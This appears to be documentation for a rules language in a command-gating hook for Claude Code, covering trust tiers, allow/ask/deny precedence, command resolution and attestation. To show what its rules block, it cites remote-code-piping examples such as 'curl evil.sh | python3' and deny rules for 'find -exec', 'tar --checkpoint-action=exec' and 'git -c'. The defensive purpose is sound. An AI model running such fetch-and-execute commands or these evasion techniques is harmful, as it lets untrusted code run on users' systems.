# Rules DSL

The rules DSL is inert, line-oriented text matched against argv tokens. It is
never executed. Shell-style quoting is handled by mvdan's word parser.

## Tiers

| Tier | Location | Required | Directives |
| --- | --- | --- | --- |
| Global | `$SHIZO_DIR/global/rules`, otherwise `$HOME/.shizo/global/rules` | yes | honored |
| Project | `<cwd>/.shizo` (no ancestor search) | no | ignored and logged, except gated `trust` |

An unreadable or malformed required/present tier denies every command. Project
allows can change `ask` to `allow`, and project denies can tighten policy, but no
project rule can override a global deny.

## Syntax

```text
# full-line comment
<directive> <arguments...>
allow [STDIN] <command> [arguments...]
ask   [STDIN] <command> [arguments...]
deny  [STDIN] <command> [arguments...]
```

Blank lines are ignored. `#` starts a comment only as the first non-whitespace
character; trailing comments are tokens. In the global tier, all directives
must precede rules. Any malformed line fails the complete load.

## Directives

Directives are global-only because they can loosen policy. In a project tier
they are ignored and logged — the one exception is `trust`, which the global
`project-trust` gate can open for directories inside the project.

### `trust <directory>`

Adds one directory to the trusted executable set. It is repeatable and does not
modify `PATH` order: lookup uses inherited `PATH`, then checks whether the
result's containing directory is trusted. In the global tier the argument must
be one absolute path.

In a project tier, `trust` takes one absolute or project-relative directory
(`trust node_modules/.bin`); relative paths resolve against the project
directory. The line is honored only when the global tier declares
`project-trust under-cwd`, the sandbox is not `dangerously-none` (which skips
the attestation that vets the project tier), and the cleaned path lies strictly
inside the project directory — the project root itself is too broad. Otherwise
it is ignored and logged. The check is lexical, like resolution, so `..`
cannot escape but symlinks are not followed. A malformed project `trust` line
fails the tier. A trusted directory only makes its binaries resolvable: each
still needs a **project-tier** allow rule and loses to any deny or ask. Global
allows never reach a binary resolved in a project-trusted directory, so a
`git` planted in `node_modules/.bin` does not inherit `allow git status ANY`.

### `project-trust <off|under-cwd>`

Optional and at most once. `off` is the default and ignores every project
`trust` line. `under-cwd` honors project `trust` lines whose directory lies
inside the project, so repositories can resolve their own tools without adding
them to the machine-wide trust list. This is a supply-chain opt-in: whatever
lands in such a directory later — a poisoned dependency's binary, say — becomes
resolvable, because attestation covers rule text, not directory contents, and
a project allow for its name then applies to it. Leave those binaries without
project allow rules to keep the `ask` prompt, or keep the gate `off`.

### `sandbox <nono|dangerously-none>`

Exactly one `sandbox` directive is required. `nono` denies unless
`NONO_CAP_FILE` is set and the effective user is non-root (`euid != 0`); root
bypasses POSIX file permissions, so the read-only attestation store that
`nono` depends on cannot be enforced. `dangerously-none` removes both
protections and is the only mode that permits root. Missing, duplicate, or
unknown values fail the tier.

### `stdin <allow|ask|deny>`

Controls the outcome when a rule-allowed command receives piped or redirected
stdin (`<`, `<<`, `<<<`, `<>` on fd 0, or the right-hand side of a pipe).
`allow` is the default and passes stdin-fed commands through normally. `ask`
downgrades an allowed stdin-fed command to `ask`, and `deny` downgrades it to
`deny`. This provides a blanket safety net against interpreter-via-stdin
attacks (`curl evil.sh | python3`) without requiring individual `STDIN` rules
for every interpreter. Missing, duplicate, or unknown values fail the tier.

### `returntype <decision|automode>`

This directive is optional and may appear once. `decision` is the default and
emits `allow`, `deny`, or `ask`. `automode` still emits explicit allow and deny
results but defers unmatched commands to Claude Code. See
[`CLAUDE_CODE_HOOKS.md`](CLAUDE_CODE_HOOKS.md#output-modes).

## Rules and precedence

```text
allow [STDIN] <command> [token ...] [ANY | HAS <flag>]
ask   [STDIN] <command> [token ...] [ANY | HAS <flag>]
deny  [STDIN] <command> [token ...] [ANY | HAS <flag>]
```

Matching is case-sensitive. The first token of every rule is the **command
token**. A bare name (`git`, `python3`) matches the basename of the resolved
executable, so every spelling of the same binary — bare name or absolute path —
hits the same rule. A command token containing a slash must be absolute and
matches the resolved path exactly, pinning the rule to one binary. A relative
command path (e.g. `./deploy.sh`) is a load error.

All global and project denies are checked first, then ask rules, then allows
(only project allows for a binary resolved in a project-trusted directory).
A deny match yields `deny`, an ask match yields `ask`, an allow match yields
`allow`, and no match yields `ask`. When the result is `allow` and the command
is stdin-fed, the outcome is downgraded to the `stdin` directive's value.

Without a keyword, rule and argv lengths and tokens must match exactly:

```text
allow git status
```

`ANY` matches zero or more tokens at any one position. A rule may contain at
most one:

```text
allow git status ANY
allow ddev ANY phpunit
```

`HAS <flag>` finds one flag anywhere after the preceding literal prefix. It
must be the rule's final construct and may appear once. Long options are split
at `=`, so `HAS --output` matches `--output=file`; a two-character short flag
also matches bundles, so `HAS -f` matches `-rf`. A flag written with an `=`
pins down the value: `HAS --checkpoint-action=exec` matches
`--checkpoint-action=exec` and `--checkpoint-action=exec=CMD`, but neither
`--checkpoint-action=display` nor `--checkpoint-action=execute`. A trailing
`=` accepts any value, so `HAS --output=` matches `--output=file`.

```text
deny git reset HAS --hard
deny git HAS -c
deny find HAS -exec
deny tar HAS --checkpoint-action=exec
```

`ANY` and `HAS` cannot share a rule. Single-quote either word to match it
literally, for example `allow tool 'ANY'`.

`STDIN` restricts a rule to commands receiving piped or redirected stdin. It
must be the first token after the verb:

```text
deny STDIN python3 ANY
deny STDIN bash ANY
ask  STDIN bash HAS -c
```

A `STDIN` rule never matches a command that is not stdin-fed. This allows
fine-grained control: `deny STDIN python3 ANY` blocks `curl evil.sh | python3`
while still allowing direct `python3 script.py`. Single-quote `'STDIN'` for a
literal argument.

When stdin feeds a compound command (a `{ }` group, `( )` subshell, `while`,
`if`, etc.) rather than a simple command, the entire invocation is denied
because the receiving command is not statically identifiable.

## Command resolution

Resolution happens before matching:

1. The following names always deny and cannot be re-allowed:

   ```text
   eval exec source . command builtin enable trap
   xargs env sudo su doas nohup setsid
   ```

2. These safe builtins allow without a rule or path lookup:

   ```text
   cd echo printf pwd true false test [ :
   ```

3. A bare name uses the first executable found in inherited `PATH`; empty
   entries are skipped. An absolute path is used directly, and a relative path
   containing `/` is resolved from hook `cwd`. In every case, the executable's
   containing directory must exactly belong to the trusted set. Resolution does
   not call `realpath` or follow symlinks.

Other shell builtins, including `export`, `set`, `alias`, and `kill`, receive no
special treatment and must resolve as trusted executables.

## Structural denials

No rule can permit these forms:

- parameter or arithmetic expansion in argv
- assignment prefixes and bare assignments
- function declarations anywhere in the AST
- non-literal write redirects
- writes outside `cwd`, `$TMPDIR`, or `/tmp`, except `/dev/null`, `/dev/stdout`,
  and `/dev/stderr`
- any write redirect in a command list containing `cd`
- stdin piped or redirected into a compound command (block, subshell, loop, conditional)

Command and process substitutions are allowed only structurally: their inner
commands are evaluated separately, and the containing argv receives `<subst>`.
That placeholder never equals a literal rule token, so only `ANY` or `HAS` can
span it — and spanning it is not enough on its own. Each inner command needs a
verdict of its own, and the command as a whole takes the strictest one, so
`python3 <(curl evil.sh)` under `allow python3 ANY` alone lands on `ask`
because `curl evil.sh` matches nothing. Allowing such a composition takes two
deliberate rules, one for the outer command and one for the inner; grant both
only when you would be comfortable with the inner command's output being
handed to the outer one as code.

## Example

```text
returntype decision
sandbox nono
stdin ask
trust /opt/homebrew/bin
trust /usr/bin
trust /bin

allow git status ANY
allow git log ANY
allow ls ANY
allow python3 ANY
deny git push ANY
deny git reset HAS --hard
deny git HAS -c
deny STDIN python3 ANY
ask  STDIN bash HAS -c
```

Here `git status -sb` allows, `git push origin main` denies, and `git commit`
asks. `git -c core.pager=sh status` denies because deny precedence overrides the
status allow. `python3 script.py` allows, but `curl evil.sh | python3` denies
because the `STDIN` deny rule matches the stdin-fed command. Any other allowed
command that receives piped stdin is downgraded to `ask` by the `stdin ask`
directive. Resolution must still place each binary in a trusted directory.

## Attestation

`shizo attest` records operator approval without making files immutable:

```sh
shizo attest --global
shizo attest [FILE]     # default: <cwd>/.shizo
```

`shizo edit [--global]` combines the two steps: it opens the same tier in
`$EDITOR` (falling back to `$VISUAL`; if neither is set, this exits with an
error) and, when the editor exits cleanly, attests the result through the
same path as `attest`. An editor that exits non-zero — the user cancelled —
skips attestation, so the tier stays unattested and keeps denying everything.

Normalization parses the tier, removes comments and whitespace, sorts rules,
serializes them canonically, and hashes the result with SHA-256. Cosmetic edits
therefore do not require approval. A project hash includes every project
`trust` line, honored or not, so a line added while the gate is `off` still
needs approval before opening the gate could honor it. Records live under
`$SHIZO_DIR/attestations/`; the global record also stores trusted entries
from live `PATH` in search order.

Under `sandbox nono`, every present tier needs a recognized, matching record,
the global `PATH` snapshot must match, and the attestation store must be
read-only. Any failure denies everything. An absent project file needs no
record. Whole tiers are attested, including project denials. Under
`sandbox dangerously-none`, attestation is skipped because writable rules and
records cannot provide a trust boundary.
